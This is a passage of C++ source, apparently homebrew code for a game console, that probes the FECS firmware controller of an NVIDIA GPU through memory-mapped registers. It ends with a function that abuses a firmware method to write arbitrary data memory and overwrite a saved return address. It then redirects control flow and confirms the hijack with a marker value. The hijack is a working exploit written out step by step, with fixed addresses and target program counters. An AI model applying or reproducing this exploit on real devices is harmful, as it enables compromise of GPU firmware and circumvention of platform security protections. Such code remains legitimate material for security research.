                        u32 got = 0, tries = 0;
                        index_reset_ok = pollMailbox(port, 1u, &got, &tries);
                        std::snprintf(line, sizeof(line),
                                      "  index reset via 0x2e arg=0: tries=%u/%u MAILBOX0=0x%08x %s\n",
                                      tries, kPollTries, got, index_reset_ok ? "OK" : "TIMEOUT");
                        append(line);
                    }

                    // FECS liveness ping after index/reset work.
                    port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for post-test ping");
                    if (port.readRaw(kFecsMailbox0) == 0u) {
                        port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for post-test ping");
                        port.write(kFecsMethodPush, kMethodIdPing,
                                   "METHOD_PUSH method 0x15 ping");
                        u32 got = 0, tries = 0;
                        ping_ok = pollMailbox(port, 1u, &got, &tries);
                        std::snprintf(line, sizeof(line),
                                      "  post-test ping: tries=%u/%u MAILBOX0=0x%08x %s\n",
                                      tries, kPollTries, got, ping_ok ? "OK" : "TIMEOUT");
                        append(line);
                    }
                }
            } else {
                port.write(kFecsHostIntEnable, hostint_enable, "HOST_INT_ENABLE restore initial");
                enable_restored =
                    (port.read(kFecsHostIntEnable, "HOST_INT_ENABLE restore readback") == hostint_enable);
            }
        }
    } else if (!preflight_ok) {
        append("  mode 6 skipped: prerequisite failed\n");
    } else {
        append("  mode 6 skipped: HOST_INT_STATUS initially nonzero\n");
    }

    if (enable_written && !enable_restored && (port.readRaw(kFecsHostIntStatus) & 1u) == 0u) {
        port.write(kFecsHostIntEnable, hostint_enable, "HOST_INT_ENABLE restore initial");
        enable_restored =
            (port.read(kFecsHostIntEnable, "HOST_INT_ENABLE restore readback") == hostint_enable);
    }
    if (mailbox_touched) {
        port.write(kFecsMailbox6, mailbox6_old, "MAILBOX6 restore initial value");
        const u32 mb6_rb = port.read(kFecsMailbox6, "MAILBOX6 restore readback");
        port.write(kFecsMailbox2, mailbox2_old, "MAILBOX2 restore initial value");
        const u32 mb2_rb = port.read(kFecsMailbox2, "MAILBOX2 restore readback");
        port.write(kFecsMailbox0, mailbox0_old, "MAILBOX0 restore initial value");
        const u32 mb0_rb = port.read(kFecsMailbox0, "MAILBOX0 restore readback");
        mailbox_restored = (mb6_rb == mailbox6_old && mb2_rb == mailbox2_old &&
                            mb0_rb == mailbox0_old);
        std::snprintf(line, sizeof(line),
                      "  mailbox restore: mailbox6=0x%08x(want 0x%08x) mailbox2=0x%08x(want 0x%08x) mailbox0=0x%08x(want 0x%08x) %s\n",
                      mb6_rb, mailbox6_old, mb2_rb, mailbox2_old, mb0_rb, mailbox0_old,
                      mailbox_restored ? "OK" : "MISMATCH");
        append(line);
    } else {
        mailbox_restored = true;
    }

    const u32 hostint_final = port.read(kFecsHostIntStatus, "FECS HOST_INT_STATUS final");
    status_clean = (hostint_final == hostint_before);

    const bool overall_ok =
        preflight_ok && int_masked && set_clear_ok && oracle_orig_read && oracle_domain_ok &&
        oracle_selftest && index_set && write_issue && write_readback && restore_ok &&
        index_reset_ok && ping_ok && enable_restored && mailbox_restored && status_clean;
    std::snprintf(line, sizeof(line),
                  "  [FECS SUMMARY mode=6]\n"
                  "    preflight=%s\n"
                  "    host_int_mask=%s\n"
                  "    host_int_set_clear=%s\n"
                  "    oracle_orig_read=%s\n"
                  "    oracle_selftest_0x8a_0x8b=%s\n"
                  "    index_set_0x3fffffcf=%s\n"
                  "    method_0x2f_issue=%s\n"
                  "    oracle_0x2f_write_readback=%s\n"
                  "    d84_restore=%s\n"
                  "    index_reset=%s\n"
                  "    fecs_ping=%s\n"
                  "    host_int_enable_restore=%s\n"
                  "    mailbox_restore=%s\n"
                  "    host_int_status_clean=%s\n"
                  "  FECS RESULT: %s\n",
                  preflight_ok ? "OK" : "FAIL",
                  int_masked ? "OK" : "FAIL",
                  set_clear_ok ? "OK" : "FAIL",
                  checkWord(set_clear_ok, oracle_orig_read),
                  checkWord(oracle_domain_ok, oracle_selftest),
                  checkWord(oracle_selftest, index_set),
                  checkWord(index_set, write_issue),
                  checkWord(write_issue, write_readback),
                  checkWord(oracle_domain_ok, restore_ok),
                  checkWord(index_set, index_reset_ok),
                  checkWord(index_set, ping_ok),
                  checkWord(enable_written, enable_restored),
                  mailbox_restored ? "OK" : "FAIL",
                  status_clean ? "OK" : "FAIL",
                  overall_ok ? "OK" : "NOT OK");
    append(line);
}

void probeFecsMethodReturnHijack(u64 va_bar0, AppendFn append) {
    char line[640];
    append("\n[FECS Method 0x2f Return-Address Control Test (gated, mode 7, BAR0 0x409000)]\n");
    if (va_bar0 == 0) {
        append("  skipped: BAR0 unmapped\n  FECS RESULT: NOT OK (BAR0 unmapped)\n");
        return;
    }

    MemoryInfo mi = {};
    u32 pi = 0;
    const Result qrc = svcQueryMemory(&mi, &pi, va_bar0);
    const bool readable = R_SUCCEEDED(qrc) && ((mi.perm & Perm_R) != 0);
    const bool writable = readable && ((mi.perm & Perm_Rw) == Perm_Rw);
    std::snprintf(line, sizeof(line),
                  "  mode=7 va=0x%016llx query_rc=0x%08x type=%u perm=0x%x readable=%u writable=%u\n",
                  static_cast<unsigned long long>(va_bar0), qrc,
                  mi.type & 0xffu, mi.perm, readable ? 1u : 0u, writable ? 1u : 0u);
    append(line);
    if (!readable) {
        append("  aborting before register access: BAR0 VA not confirmed readable\n"
               "  FECS RESULT: NOT OK (BAR0 VA not readable)\n");
        return;
    }

    Port port = { reinterpret_cast<volatile u32*>(va_bar0), append };
    const u32 cpuctl = port.read(kFecsCpuctl, "FECS CPUCTL");
    const u32 hwcfg = port.read(kFecsHwcfg, "FECS HWCFG");
    const u32 fs = port.read(kFecsFs, "FECS FS");
    const u32 sctl = port.read(kFecsSctl, "FECS SCTL");
    const u32 imem_plm = port.read(kFecsImemPlm, "FECS IMEM_PRIV_LEVEL_MASK");
    const u32 dmem_plm = port.read(kFecsDmemPlm, "FECS DMEM_PRIV_LEVEL_MASK");
    const u32 hostint_before = port.read(kFecsHostIntStatus, "FECS HOST_INT_STATUS initial");
    const u32 hostint_enable = port.read(kFecsHostIntEnable, "FECS HOST_INT_ENABLE initial");
    const u32 mailbox0_old = port.read(kFecsMailbox0, "FECS MAILBOX0 initial");
    const u32 mailbox2_old = port.read(kFecsMailbox2, "FECS MAILBOX2 initial");
    const u32 mailbox6_old = port.read(kFecsMailbox6, "FECS MAILBOX6 initial");

    const u32 dmem_bytes = ((hwcfg >> 9) & 0x1ffu) << 8;
    const u32 num_gpcs = fs & 0x1fu;
    const bool halted = (cpuctl & (1u << 4)) != 0;
    const bool fs_ok = (num_gpcs >= 1u && num_gpcs <= 3u);
    const bool fatal = (hwcfg == 0xffffffffu || hwcfg == 0);
    const bool geometry_ok = !fatal && dmem_bytes >= (kScratchAddr + 4u);
    const bool preflight_ok = !fatal && geometry_ok && fs_ok && !halted && writable;

    constexpr u32 kContinuationPc = 0x00007ebfu; // main loop after `lcall 0x306e` returns
    constexpr u32 kTargetPc = 0x000026d9u;       // 0x26d9: mailbox2 = D[0xd84]; ret
    constexpr u32 kReturnSlotAddr = 0x27d0u;     // lcall 0x306e return address
    constexpr u32 kNextSlotAddr = 0x27d4u;       // next word consumed by target `ret`
    constexpr u32 kHijackMarker = 0x42424242u;

    std::snprintf(line, sizeof(line),
                  "  cpuctl=0x%08x halted=%u hwcfg=0x%08x dmem_bytes=0x%x fs=0x%08x gpcs=%u fs_ok=%u\n"
                  "  sctl=0x%08x imem_plm=0x%08x dmem_plm=0x%08x\n"
                  "  host_int_enable=0x%08x host_int_status=0x%08x mailbox0=0x%08x mailbox2=0x%08x mailbox6=0x%08x\n"
                  "  plan: D[0x%04x]=0x%08x marker, D[0x%04x]=0x%08x continuation, D[0x%04x]=0x%08x target\n",
                  cpuctl, halted ? 1u : 0u, hwcfg, dmem_bytes, fs, num_gpcs, fs_ok ? 1u : 0u,
                  sctl, imem_plm, dmem_plm,
                  hostint_enable, hostint_before, mailbox0_old, mailbox2_old, mailbox6_old,
                  kOracleAddr, kHijackMarker, kNextSlotAddr, kContinuationPc,
                  kReturnSlotAddr, kTargetPc);
    append(line);

    bool enable_written = false;
    bool int_masked = false;
    bool set_clear_ok = false;
    bool marker_write_ok = false;
    bool marker_verify_ok = false;
    bool continuation_write_ok = false;
    bool target_write_ok = false;
    bool control_flow_hijack_ok = false;
    bool post_hijack_ping_ok = false;
    bool enable_restored = false;
    bool mailbox_restored = false;
    bool status_clean = false;
    bool mailbox_touched = false;

    if (preflight_ok && hostint_before == 0u) {
        enable_written = true;
        port.write(kFecsHostIntEnable, 0u, "HOST_INT_ENABLE mask (0)");
        const u32 en_rb = port.read(kFecsHostIntEnable, "HOST_INT_ENABLE readback");
        int_masked = ((en_rb & kFecsHostEnableWritableMask) == 0u);
        std::snprintf(line, sizeof(line),
                      "  interrupt mask: readback=0x%08x writable_mask=0x%08x %s\n",
                      en_rb, kFecsHostEnableWritableMask, int_masked ? "OK" : "FAIL");
        append(line);
        if (!int_masked) {
            append("  writable interrupt-enable bits did not clear; aborting before writes\n");
            port.write(kFecsHostIntEnable, hostint_enable, "HOST_INT_ENABLE restore initial");
            enable_restored =
                (port.read(kFecsHostIntEnable, "HOST_INT_ENABLE restore readback") == hostint_enable);
        } else {
            port.write(kFecsHostIntSet, 1u, "HOST_INT_SET bit0 (pre-test)");
            const u32 st_set = port.read(kFecsHostIntStatus, "HOST_INT_STATUS after SET pre-test");
            port.write(kFecsHostIntClear, st_set, "HOST_INT_CLEAR pre-test status");
            const u32 st_clr = port.read(kFecsHostIntStatus, "HOST_INT_STATUS after CLEAR pre-test");
            set_clear_ok = ((st_set & 1u) != 0u && st_clr == 0u);
            std::snprintf(line, sizeof(line),
                          "  host_int pre-test: set_status=0x%08x clear_readback=0x%08x %s\n",
                          st_set, st_clr, set_clear_ok ? "OK" : "FAIL");
            append(line);

            if (set_clear_ok) {
                mailbox_touched = true;
                marker_write_ok = writeDmemVia2f(port, kOracleAddr, kHijackMarker, append,
                                                 "marker D[0xd84]");
                if (marker_write_ok) {
                    port.write(kFecsMailbox2, kMailboxSentinel,
                               "MAILBOX2 sentinel for 0x8b marker verify");
                    port.write(kFecsMethodData, 0u, "METHOD_DATA arg=0 for 0x8b marker verify");
                    port.write(kFecsMethodPush, kMethodIdFlagRead,
                               "METHOD_PUSH method 0x8b marker verify");
                    u32 mv = 0, mt = 0;
                    marker_verify_ok = pollReg(port, kFecsMailbox2, kHijackMarker, &mv, &mt);
                    std::snprintf(line, sizeof(line),
                                  "  marker verify via 0x8b: tries=%u/%u MAILBOX2=0x%08x expected=0x%08x %s\n",
                                  mt, kPollTries, mv, kHijackMarker,
                                  marker_verify_ok ? "OK" : "TIMEOUT/MISMATCH");
                    append(line);
                }

                if (marker_verify_ok) {
                    continuation_write_ok = writeDmemVia2f(
                        port, kNextSlotAddr, kContinuationPc, append, "return continuation D[0x27d4]");
                }

                if (continuation_write_ok) {
                    port.write(kFecsMailbox2, kMailboxSentinel,
                               "MAILBOX2 sentinel for hijack marker");
                    target_write_ok = writeDmemVia2f(port, kReturnSlotAddr, kTargetPc, append,
                                                     "return target D[0x27d0]");
                }

                if (target_write_ok) {
                    // The method 0x2f invocation that wrote D[0x27d0] now returns to
                    // 0x26d9 (writes D[0xd84] to MAILBOX2) and then returns to
                    // D[0x27d4]=0x7ebf, resuming main with sp shifted by +4.
                    u32 hv = 0, ht = 0;
                    control_flow_hijack_ok =
                        pollReg(port, kFecsMailbox2, kHijackMarker, &hv, &ht);
                    std::snprintf(line, sizeof(line),
                                  "  control-flow hijack marker: tries=%u/%u MAILBOX2=0x%08x expected=0x%08x %s\n",
                                  ht, kPollTries, hv, kHijackMarker,
                                  control_flow_hijack_ok ? "OK" : "TIMEOUT/MISMATCH");
                    append(line);

                    if (control_flow_hijack_ok) {
                        port.write(kFecsMailbox0, 0u, "MAILBOX0 clear for post-hijack ping");
                        if (port.readRaw(kFecsMailbox0) == 0u) {
                            port.write(kFecsMethodData, 0u,
                                       "METHOD_DATA arg=0 for post-hijack ping");
                            port.write(kFecsMethodPush, kMethodIdPing,
                                       "METHOD_PUSH method 0x15 post-hijack ping");
                            u32 pv = 0, pt = 0;
                            post_hijack_ping_ok = pollMailbox(port, 1u, &pv, &pt);
                            std::snprintf(line, sizeof(line),
                                          "  post-hijack ping: tries=%u/%u MAILBOX0=0x%08x %s\n",
                                          pt, kPollTries, pv,
                                          post_hijack_ping_ok ? "OK" : "TIMEOUT");
                            append(line);
                        }
                    }
                }
            } else {
                port.write(kFecsHostIntEnable, hostint_enable, "HOST_INT_ENABLE restore initial");
                enable_restored =
                    (port.read(kFecsHostIntEnable, "HOST_INT_ENABLE restore readback") == hostint_enable);
            }
        }
    } else if (!preflight_ok) {
        append("  mode 7 skipped: prerequisite failed\n");
    } else {
        append("  mode 7 skipped: HOST_INT_STATUS initially nonzero\n");
    }

    if (enable_written && !enable_restored && (port.readRaw(kFecsHostIntStatus) & 1u) == 0u) {
        port.write(kFecsHostIntEnable, hostint_enable, "HOST_INT_ENABLE restore initial");
        enable_restored =
            (port.read(kFecsHostIntEnable, "HOST_INT_ENABLE restore readback") == hostint_enable);
    }
    if (mailbox_touched) {
        port.write(kFecsMailbox6, mailbox6_old, "MAILBOX6 restore initial value");
        const u32 mb6_rb = port.read(kFecsMailbox6, "MAILBOX6 restore readback");
        port.write(kFecsMailbox2, mailbox2_old, "MAILBOX2 restore initial value");
        const u32 mb2_rb = port.read(kFecsMailbox2, "MAILBOX2 restore readback");
        port.write(kFecsMailbox0, mailbox0_old, "MAILBOX0 restore initial value");
        const u32 mb0_rb = port.read(kFecsMailbox0, "MAILBOX0 restore readback");
        mailbox_restored = (mb6_rb == mailbox6_old && mb2_rb == mailbox2_old &&
                            mb0_rb == mailbox0_old);
        std::snprintf(line, sizeof(line),
                      "  mailbox restore: mailbox6=0x%08x(want 0x%08x) mailbox2=0x%08x(want 0x%08x) mailbox0=0x%08x(want 0x%08x) %s\n",
                      mb6_rb, mailbox6_old, mb2_rb, mailbox2_old, mb0_rb, mailbox0_old,
                      mailbox_restored ? "OK" : "MISMATCH");
        append(line);
    } else {
        mailbox_restored = true;
    }

    const u32 hostint_final = port.read(kFecsHostIntStatus, "FECS HOST_INT_STATUS final");
    status_clean = (hostint_final == hostint_before);

    const bool overall_ok =
        preflight_ok && int_masked && set_clear_ok && marker_write_ok && marker_verify_ok &&
        continuation_write_ok && target_write_ok && control_flow_hijack_ok &&
        post_hijack_ping_ok && enable_restored && mailbox_restored && status_clean;
    append("  NOTE: any mode-7 attempt requires a console reboot after collecting this log\n");
    std::snprintf(line, sizeof(line),
                  "  [FECS SUMMARY mode=7]\n"
                  "    preflight=%s\n"
                  "    host_int_mask=%s\n"
                  "    host_int_set_clear=%s\n"
                  "    marker_0x2f_write=%s\n"
                  "    marker_0x8b_verify=%s\n"
                  "    continuation_D27d4_write=%s\n"
                  "    return_D27d0_target_write=%s\n"
                  "    control_flow_hijack_marker=%s\n"
                  "    post_hijack_ping=%s\n"
                  "    host_int_enable_restore=%s\n"
                  "    mailbox_restore=%s\n"
                  "    host_int_status_clean=%s\n"
                  "  FECS RESULT: %s\n",
                  preflight_ok ? "OK" : "FAIL",
                  int_masked ? "OK" : "FAIL",
                  set_clear_ok ? "OK" : "FAIL",
                  checkWord(set_clear_ok, marker_write_ok),
                  checkWord(marker_write_ok, marker_verify_ok),
                  checkWord(marker_verify_ok, continuation_write_ok),
                  checkWord(continuation_write_ok, target_write_ok),
                  checkWord(target_write_ok, control_flow_hijack_ok),
                  checkWord(control_flow_hijack_ok, post_hijack_ping_ok),
                  checkWord(enable_written, enable_restored),
                  mailbox_restored ? "OK" : "FAIL",
                  status_clean ? "OK" : "FAIL",
                  overall_ok ? "OK" : "NOT OK");
    append(line);
}

} // namespace nvgpu_audit
